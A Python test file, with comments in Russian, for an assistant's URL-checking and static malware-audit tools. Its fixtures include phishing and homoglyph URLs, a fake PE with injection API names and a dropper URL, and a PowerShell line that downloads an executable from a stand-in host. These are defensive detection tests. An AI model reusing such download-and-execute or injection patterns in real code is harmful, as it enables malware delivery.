"""Тесты аудита ссылок (urlscan) и статического реверс-аудита (rea/reverse-skill)."""
from __future__ import annotations

import os
import struct

import noah.actions as A
from noah.actions import execute


def test_security_audit_actions_registered_safe():
    for name in ("check_url", "reverse_audit"):
        assert name in A.REGISTRY
        assert A.REGISTRY[name].risk_for({}) == "safe"


def test_check_url_heuristics_and_privacy(monkeypatch):
    # 1. Доверенный домен
    ok = execute("check_url", {"url": "https://github.com/hanoric11-ops/Noah"})
    assert "verdict=safe" in ok and "белом списке" in ok

    # 2. javascript:/data:
    js_res = execute("check_url", {"url": "javascript:alert(1)"})
    assert "verdict=high_risk" in js_res and "95/100" in js_res

    # 3. @-подмена + двойное расширение .pdf.exe + IP
    phish = execute("check_url", {"url": "http://sberbank.ru@192.0.2.5/invoice.pdf.exe?token=secret123"})
    assert "verdict=high_risk" in phish
    assert "«@»" in phish and "двойное" in phish and "прямой IP" in phish

    # 4. Омоглиф (смешение кириллицы и латиницы в домене)
    homo = execute("check_url", {"url": "https://gооgle.com/login"})
    assert "verdict=high_risk" in homo and "омоглиф" in homo.lower()

    # 5. При online=True отправляется ТОЛЬКО domain:<host>, без токена/пути
    seen = {}

    class _FakeResp:
        status_code = 200

        def json(self):
            return {"total": 3, "results": [{}, {}, {}]}

    import requests

    def _fake_get(url, params=None, **_kw):
        seen["url"] = url
        seen["params"] = dict(params or {})
        return _FakeResp()

    monkeypatch.setattr(requests, "get", _fake_get)
    res_on = execute("check_url", {"url": "https://example.zip/path?token=MY_SECRET", "online": True})
    assert "urlscan.io: найдено публичных сканов домена — 3" in res_on
    assert seen["params"].get("q") == "domain:example.zip"
    assert "MY_SECRET" not in str(seen)


def _build_minimal_pe(*, section_name: bytes = b".text\x00\x00\x00",
                      payload: bytes = b"Hello world",
                      extra_strings: bytes = b"") -> bytes:
    """Собрать минимальный валидный PE-файл в памяти (только для теста)."""
    dos = bytearray(0x80)
    dos[0:2] = b"MZ"
    struct.pack_into("<I", dos, 0x3C, 0x80)

    pe_hdr = bytearray(24)
    pe_hdr[0:4] = b"PE\x00\x00"
    # Machine=x64 (0x8664), NumberOfSections=1, SizeOfOptionalHeader=0
    struct.pack_into("<HHIIIHH", pe_hdr, 4, 0x8664, 1, 0, 0, 0, 0, 0x0022)

    sec_hdr = bytearray(40)
    sec_hdr[0:8] = section_name[:8].ljust(8, b"\x00")
    raw_ptr = 0x80 + 24 + 40
    sec_data = payload + extra_strings
    struct.pack_into("<IIII", sec_hdr, 8, len(sec_data), 0x1000, len(sec_data), raw_ptr)
    return bytes(dos + pe_hdr + sec_hdr + sec_data)


def test_reverse_audit_pe_elf_entropy_and_scripts(tmp_path):
    # 1. Чистый текстовый файл
    txt = tmp_path / "readme.txt"
    txt.write_text("Обычный безопасный документ.\n", encoding="utf-8")
    r_txt = execute("reverse_audit", {"path": str(txt)})
    assert "Вердикт: clean" in r_txt

    # 2. Подозрительный PE (UPX-секция + опасные WinAPI + URL + высокая энтропия)
    high_ent = bytes((i * 73 + 19) % 256 for i in range(512))
    pe_bytes = _build_minimal_pe(
        section_name=b"UPX0\x00\x00\x00\x00",
        payload=high_ent,
        extra_strings=(
            b"\x00VirtualAlloc\x00WriteProcessMemory\x00CreateRemoteThread\x00"
            b"http://198.51.100.7/dropper.bin\x00"
        ),
    )
    exe_p = tmp_path / "sample.exe"
    exe_p.write_bytes(pe_bytes)
    r_pe = execute("reverse_audit", {"path": str(exe_p)})
    assert "Windows PE (MZ)" in r_pe
    assert "x86-64 (64-bit)" in r_pe
    assert "UPX0" in r_pe
    assert "VirtualAlloc" in r_pe
    assert "http://198.51.100.7/dropper.bin" in r_pe
    assert "Вердикт: high_risk" in r_pe

    # 3. ELF заголовок
    elf = bytearray(64)
    elf[0:4] = b"\x7fELF"
    elf[4] = 2  # 64-bit
    elf[5] = 1  # little-endian
    struct.pack_into("<HH", elf, 16, 3, 0x3E)  # ET_DYN
    so_p = tmp_path / "libtest.so"
    so_p.write_bytes(bytes(elf))
    r_elf = execute("reverse_audit", {"path": str(so_p)})
    assert "Linux ELF" in r_elf and "64-bit little" in r_elf and "ET_DYN" in r_elf

    # 4. Вредоносный PowerShell-скрипт (без запуска!)
    ps1 = tmp_path / "evil.ps1"
    ps1.write_text("Invoke-WebRequest http://evil.test/a.exe; Invoke-EncodedCommand AAA", encoding="utf-8")
    r_ps = execute("reverse_audit", {"path": str(ps1)})
    assert "Вердикт: high_risk" in r_ps or "Вердикт: suspicious" in r_ps

    # 5. Несуществующий файл и папка
    assert "файл не найден" in execute("reverse_audit", {"path": str(tmp_path / "missing.bin")})
    assert "не является обычным файлом" in execute("reverse_audit", {"path": str(tmp_path)})


def test_reverse_audit_blocks_oversized_file(tmp_path, monkeypatch):
    import noah.actions.security_audit as sa
    big = tmp_path / "big.bin"
    big.write_bytes(b"A" * 2048)
    monkeypatch.setattr(sa, "_MAX_AUDIT_BYTES", 1024)
    out = execute("reverse_audit", {"path": str(big)})
    assert "слишком велик" in out
    assert os.path.isfile(big)  # файл не удалялся и не менялся
